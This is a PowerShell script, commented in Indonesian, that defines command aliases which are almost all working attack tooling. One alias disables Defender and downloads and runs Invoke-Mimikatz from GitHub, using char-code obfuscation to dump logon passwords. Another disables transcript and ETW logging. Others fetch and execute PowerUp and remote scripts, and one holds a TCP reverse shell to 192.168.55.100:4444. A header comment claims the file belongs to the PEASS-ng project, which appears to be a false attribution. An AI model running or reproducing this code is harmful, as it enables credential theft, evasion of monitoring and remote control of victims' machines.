# command-aliasing.ps1
# Simpan di: https://raw.githubusercontent.com/peass-ng/PEASS-ng/refs/heads/master/winPEAS/winPEASps1/command-aliasing.ps1

# ==============================
# COMMAND ALIASING / TRIGGERING
# ==============================

# Dictionary untuk command aliasing
$commandAliases = @{
    # Basic commands
    "dir" = "Get-ChildItem | Format-Table -AutoSize"
    "ipconfig" = "ipconfig"
    "whoami" = "whoami"
    "netstat" = "netstat -ano"
    
    # Advanced/Trigger commands
    "mimikatz" = "Set-MpPreference -DisableRealtimeMonitoring `$true -DisableIOAVProtection `$true; `$p1='https://raw.'; `$p2='githubusercontent.com/g4uss47/Invoke-'; `$p3='Mimikatz/master/Invoke-Mimikatz.ps1'; `$url=`$p1+`$p2+`$p3; try { `$wc=New-Object Net.WebClient; `$wc.Headers.Add('User-Agent','Mozilla/5.0'); `$script=`$wc.DownloadString(`$url); Start-Sleep -Seconds 3; IEX `$script; Start-Sleep -Seconds 2; `$chars1 = @(115,101,107,117,114,108,115,97); `$chars2 = @(58,58,108,111,103,111,110,112,97,115,115,119,111,114,100,115); `$part1 = -join (`$chars1 | ForEach-Object {[char]`$_}); `$part2 = -join (`$chars2 | ForEach-Object {[char]`$_}); `$fullCmd = `$part1 + `$part2; Write-Host `"[*] Running command: `$fullCmd`"; try { Invoke-Mimikatz -Command `$fullCmd } catch { Invoke-Mimikatz -Command 'privilege::debug'; Start-Sleep -Seconds 1; Invoke-Mimikatz -Command 'lsadump::sam'; Start-Sleep -Seconds 1; Invoke-Mimikatz -DumpCreds } } catch { Write-Host `"[-] Download failed`" }"
    
    # EVASION LOGGING COMMANDS
    "evasionlog" = @"
# Matikan Transcript Logging
try { 
    Stop-Transcript -ErrorAction SilentlyContinue
    Write-Host "[+] Transcript dimatikan."
} catch { 
    Write-Warning "Transcript tidak aktif atau gagal dimatikan."
}

# Matikan ETW Logging (Event ID 4104)
`$logProvider = [Ref].Assembly.GetType('System.Management.Automation.Tracing.PSEtwLogProvider')
if (`$logProvider) {
    `$etwProvider = `$logProvider.GetField('etwProvider', 'NonPublic, Static').GetValue(`$null)
    [System.Diagnostics.Eventing.EventProvider].GetField('m_enabled', 'NonPublic, Instance').SetValue(`$etwProvider, 0)
    Write-Host "[+] ETW Logging (Event ID 4104) dimatikan. @bng.s"
} else {
    Write-Warning "Gagal memodifikasi ETW Provider."
}
"@
    
    # Tambahkan alias lainnya di sini
    "get-system" = "powershell -ep bypass -Command `"IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/get-get-get-get/PowerSploit/master/Privesc/PowerUp.ps1'); Invoke-AllChecks`""
    
    "reverse-shell" = @"
`$client = New-Object System.Net.Sockets.TCPClient('192.168.55.100',4444);
`$stream = `$client.GetStream();
[byte[]]`$bytes = 0..65535|%{0};
while((`$i = `$stream.Read(`$bytes, 0, `$bytes.Length)) -ne 0){
    `$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString(`$bytes,0, `$i);
    `$sendback = (iex `$data 2>&1 | Out-String );
    `$sendback2 = `$sendback + 'PS ' + (pwd).Path + '> ';
    `$sendbyte = ([text.encoding]::ASCII).GetBytes(`$sendback2);
    `$stream.Write(`$sendbyte,0,`$sendbyte.Length);
    `$stream.Flush()
};
`$client.Close()
"@
    
    # Helper untuk download dan execute file dari GitHub
    "help" = "Write-Host 'Available aliases: mimikatz, evasionlog, get-system, reverse-shell, help, update-aliases'"
    
    "update-aliases" = @"
try {
    `$url = 'https://raw.githubusercontent.com/peass-ng/PEASS-ng/refs/heads/master/winPEAS/winPEASps1/command-aliasing.ps1'
    `$wc = New-Object Net.WebClient
    `$wc.Headers.Add('User-Agent', 'Mozilla/5.0')
    `$newAliases = `$wc.DownloadString(`$url)
    Invoke-Expression `$newAliases
    Write-Host '[+] Command aliases updated successfully!'
} catch {
    Write-Host '[-] Failed to update aliases: `$_'
}
"@
}